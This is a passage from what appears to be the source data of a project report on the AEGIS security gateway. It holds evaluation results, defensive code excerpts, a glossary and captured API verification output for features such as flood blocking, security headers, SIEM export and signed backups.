], "Table E.1: Live verification run against the running deployment \u2014 nineteen checks, all passed."),
("P", "Taken together, the three levels of evaluation described in Section 3.4 produced the consolidated result in Table E.2. Across every level no run produced a failed check or a successful attack: the automated suite recorded 173 of 178 tests passing with the remaining five skipped for want of a live browser target, the live verification tool passed all nineteen checks, and the red-team scenario blocked all seventeen attacks while serving all three benign requests."),
("TBL", ["Evaluation level", "What it exercises", "Result"], [
 ["Automated unit and integration suite (pytest)", "178 tests across 35 modules", "173 passed, 5 skipped, 0 failed (~52 s)"],
 ["Resilience and security experiments (E1\u2013E10)", "10 fault-injection experiments on a live cluster", "Expected outcome met; metrics recorded"],
 ["Live verification and red-team (running deployment)", "19 live checks; 17 attacks and 3 benign requests", "19/19 checks pass; 17/17 blocked, 3/3 served"],
], "Table E.2: Consolidated result of the three-level evaluation of AEGIS."),
("P", "These results confirm that the capabilities described in this report are present and working on the running platform and are not simulated."),

("APP", "Appendix F: Advanced Technology Excerpts"),
("P", "This appendix presents short, representative excerpts from the advanced capabilities described in Section 3.3. They are simplified for readability but reflect the real implementation; sensitive values such as keys and passwords never appear in source or configuration."),
("P", "F.1 Inline denial-of-service guard. The guard reports a flooding source exactly once when it crosses the threshold within the sliding window, after which the gateway installs a cluster-wide block:"),
("CODE", """def check(self, ip, now=None):
    now = now or time.time()
    q = self.hits[ip]
    q.append(now)
    while q and q[0] < now - self.window:      # slide the window
        q.popleft()
    if len(q) >= self.threshold and ip not in self.tripped:
        self.tripped[ip] = now                 # report the flood once
        return True
    return False"""),
("P", "F.2 Live compliance mapping. Each control is evaluated against the platform's real state and returns a status with the evidence behind it, so the dashboard reflects genuine posture:"),
("CODE", """Control(\"PR.AA\", \"Identity & access\", lambda s: (
    \"pass\" if s[\"passkey_users\"] > 0 and s[\"mfa_users\"] > 0
    else \"partial\" if s[\"mfa_users\"] > 0 else \"fail\",
    f\"{s['mfa_users']} MFA / {s['passkey_users']} passkey users\"))
Control(\"RC.CO\", \"Audit integrity\", lambda s: (
    \"pass\" if s[\"log_verified\"] else \"fail\",
    f\"transparency log verified: {s['log_verified']}\"))"""),
("P", "F.3 Opt-in OpenTelemetry tracing. Tracing is enabled only when an exporter or endpoint is configured, so it imposes no cost by default:"),
("CODE", """def setup_tracing(app, service_name=\"aegis-gateway\", exporter=None):
    if exporter is None and not enabled():
        return None                            # dormant unless configured
    provider = build_provider(service_name, exporter)
    FastAPIInstrumentor.instrument_app(app, tracer_provider=provider)
    app.state.tracer_provider = provider
    return provider"""),
("P", "F.4 External threat-intelligence feed. A provider parses a third-party response into a normalised verdict and fails soft, so an unreachable feed degrades to \u201cno external data\u201d rather than breaking reputation scoring:"),
("CODE", """async def lookup(self, ip, client):
    try:
        r = await client.get(f\"https://{self.host}/api/v2/check\",
                             params={\"ipAddress\": ip, \"maxAgeInDays\": 90},
                             headers={\"Key\": self.key})
        if r.status_code != 200:
            return None
        d = r.json().get(\"data\", {})
    except (httpx.HTTPError, ValueError):
        return None                            # fail soft
    score = int(d.get(\"abuseConfidenceScore\", 0) or 0)
    return FeedVerdict(\"abuseipdb\", score, f\"{d.get('totalReports',0)} reports\")"""),
("P", "F.5 Externally managed secrets. The Helm chart renders no cleartext secret when an externally managed one (Sealed Secrets or the External Secrets Operator) is supplied:"),
("CODE", """# values.yaml
secrets:
  create: true            # false -> use an external Secret instead
  secretName: aegis-secrets

# template core.yaml
{{- if .Values.secrets.create }}
apiVersion: v1
kind: Secret
metadata: { name: {{ .Values.secrets.secretName }} }
# ... stringData rendered only in this branch ...
{{- end }}"""),

("APP", "Appendix G: Glossary and Abbreviations"),
("P", "This appendix defines the principal technical terms and abbreviations used throughout the report, for the reader's convenience."),
("TBL", ["Term / abbreviation", "Meaning"], [
 ["AEGIS", "Advanced Enterprise Gateway and Infrastructure Security \u2014 the platform developed in this project"],
 ["WAF", "Web Application Firewall \u2014 inspects application-layer requests and blocks malicious ones"],
 ["CDN", "Content-Delivery Network \u2014 replicates content across edges closer to users"],
 ["DDoS", "Distributed Denial-of-Service \u2014 an attack that exhausts a target's resources from many sources"],
 ["Zero Trust", "A security model that authenticates, authorises and inspects every request rather than trusting a network perimeter"],
 ["mTLS", "Mutual Transport Layer Security \u2014 both client and server authenticate with certificates"],
 ["Ed25519", "An elliptic-curve digital-signature algorithm used to sign content in AEGIS"],
 ["SHA-256", "A 256-bit cryptographic hash from the Secure Hash Standard, used for digests and the Merkle log"],
 ["Merkle tree", "A hash tree whose signed root makes any change to the logged history detectable"],
 ["RBAC", "Role-Based Access Control \u2014 permissions granted according to a user's role"],
 ["MFA", "Multi-Factor Authentication \u2014 authentication using more than one independent factor"],
 ["FIDO2 / WebAuthn", "Standards for passwordless, phishing-resistant public-key authentication (passkeys)"],
 ["SOAR", "Security Orchestration, Automation and Response \u2014 automated playbooks acting on security events"],
 ["SIEM", "Security Information and Event Management \u2014 a platform that correlates security events across sources"],
 ["Honeypot", "A decoy resource with no legitimate use, so any interaction with it is treated as hostile"],
 ["MITRE ATT&CK", "A knowledge base of adversary tactics and techniques used to classify detections"],
 ["STRIDE", "A threat-modelling taxonomy: Spoofing, Tampering, Repudiation, Information disclosure, Denial of service, Elevation of privilege"],
 ["CVSS / CWE", "Common Vulnerability Scoring System / Common Weakness Enumeration \u2014 severity scoring and weakness classification"],
 ["NIST CSF", "The NIST Cybersecurity Framework, a control framework the platform maps its state to"],
 ["OWASP", "Open Worldwide Application Security Project \u2014 publishes the Top 10 web risks and related standards"],
 ["JWT / OAuth 2.0", "JSON Web Token / an authorisation framework \u2014 stateless tokens and delegated access for APIs"],
 ["TLS 1.3 / ACME", "The current Transport Layer Security version / the protocol for automatic certificate issuance"],
 ["Isolation Forest", "An unsupervised machine-learning algorithm used for anomaly detection"],
 ["RTO / RPO", "Recovery Time Objective / Recovery Point Objective \u2014 disaster-recovery targets for downtime and data loss"],
], "Table G.1: Glossary of principal terms and abbreviations used in this report."),

("APP", "Appendix H: Verification Evidence for the Advanced Capabilities"),
("P", "This appendix records genuine output captured by exercising the eight advanced capabilities of Section 3.3 (subsections 3.3.11\u20133.3.18) against the running platform through its API. Every response below was produced by the real implementation; none is fabricated. Secret values are truncated for print \u2014 an API key, a token and a signature are shown only by their prefix \u2014 and no password appears anywhere, in keeping with the project's handling of credentials."),
("P", "H.1 Security response headers and Content Security Policy (Section 3.3.11). Querying the header policy returns the strict profile and the nonce-based policy applied to HTML responses:"),
("CODE", """GET /api/headers  (profile: strict)
content-security-policy:
  default-src 'self'; script-src 'self' 'nonce-lYl5XjxxhWVQZcUEhdEXtw';
  style-src 'self' 'nonce-lYl5XjxxhWVQZcUEhdEXtw'; img-src 'self' data:;
  object-src 'none'; base-uri 'self'; frame-ancestors 'none'; form-action 'self'
strict-transport-security: max-age=31536000; includeSubDomains
x-frame-options: DENY        x-content-type-options: nosniff
cross-origin-opener-policy: same-origin   cross-origin-embedder-policy: require-corp"""),
("P", "H.2 SIEM export (Section 3.3.12). Events are exported in ArcSight Common Event Format; the critical event for the outlier source is scored 9 on the CEF scale:"),
("CODE", """GET /api/export/events?format=cef
CEF:0|AEGIS|AEGIS-Gateway|1.0|sqli-1|SQL injection blocked|7| rt=1798135330
  cat=waf dvc=gw-1 src=203.0.113.11 request=/x11 app=portal cs1Label=attack cs1=T1190
CEF:0|AEGIS|AEGIS-Gateway|1.0|sqli-1|blocked|9| rt=1798135330 cat=waf dvc=gw-1
  src=66.66.66.66 request=/admin app=portal cs1Label=attack cs1=T1190"""),
("P", "H.3 Service accounts and scoped API keys (Section 3.3.13). A key is returned once at creation; the listing never discloses the secret:"),
("CODE", """POST /api/apikeys  {name:"siem-exporter", role:"analyst",
                    scopes:["events:read","export"]}
->  {ok:true, id:1, prefix:"6e6a11f8a2",
     key:"aegk_6e6a11f8a...(shown once, not stored)"}
GET /api/apikeys
->  [{name:"siem-exporter", prefix:"6e6a11f8a2", role:"analyst",
      scopes:["events:read","export"], revoked:false}]   # no secret returned"""),
("P", "H.4 Operationalised anomaly model (Section 3.3.14). Training persists a versioned model with a signed card; scoring then serves predictions from the persisted model and ranks the injected outlier first. The dataset here is a small demonstration set:"),
("CODE", """POST /api/ml/train
->  card: {version:"20261224-180210-267a", algo:"IsolationForest", n_samples:13,
          params:{n_estimators:200, contamination:0.1}, sha256:"653a1c0e...",
          threshold:0.4365}
GET /api/ml/score
->  {ready:true, model_version:"20261224-180210-267a", advisory_only:true,
     sources_scored:13, top:{source_ip:"66.66.66.66", score:1.0, anomaly:true}}"""),
("P", "H.5 Bot and automation detection (Section 3.3.15). With the policy in blocking mode, a command-line client is classified as a tool with its reason and confidence:"),
("CODE", """GET /api/bots  (mode: block)
->  {mode:"block", block_categories:["tool","headless","suspicious"],
     allow_crawlers:true,
     sample:{category:"tool", is_bot:true, score:0.95,
             reasons:["command-line/library User-Agent (python-requests/2.32)"]}}"""),
("P", "H.6 Stateless access token (Section 3.3.16). An authenticated caller mints a short-lived HS256 token carrying its role; any gateway verifies it without a database lookup:"),
("CODE", """POST /api/tokens  {ttl:3600}
->  {access_token:"eyJhbGciOiJIUzI1NiIsInR5cCI6...(truncated)",
     token_type:"Bearer", expires_in:3600, role:"superadmin"}
# decoder accepts HS256 only; the 'none' algorithm and any substitute are rejected"""),
("P", "H.7 Signed backup (Section 3.3.17). The configuration export is sealed with an HMAC that restore verifies before applying anything:"),
("CODE", """GET /api/backup/export
->  {v:1, alg:"HS256",
     counts:{settings:2, protected_apps:2, ip_blocks:0},
     hmac:"12f630d57095038c...(64-hex HMAC-SHA256)}"""),
("P", "H.8 Policy-as-Code (Section 3.3.18). A dry run of the active ruleset against a sample request returns the decision and the matching rule, without affecting live traffic:"),
("CODE", """POST /api/policy/test  {method:"POST", path:"/admin/users"}
->  {decision:{action:"block", rule:"block-admin-POST", severity:"high",
     matched:[{id:"block-admin-POST", action:"block", severity:"high"}]}}"""),
]
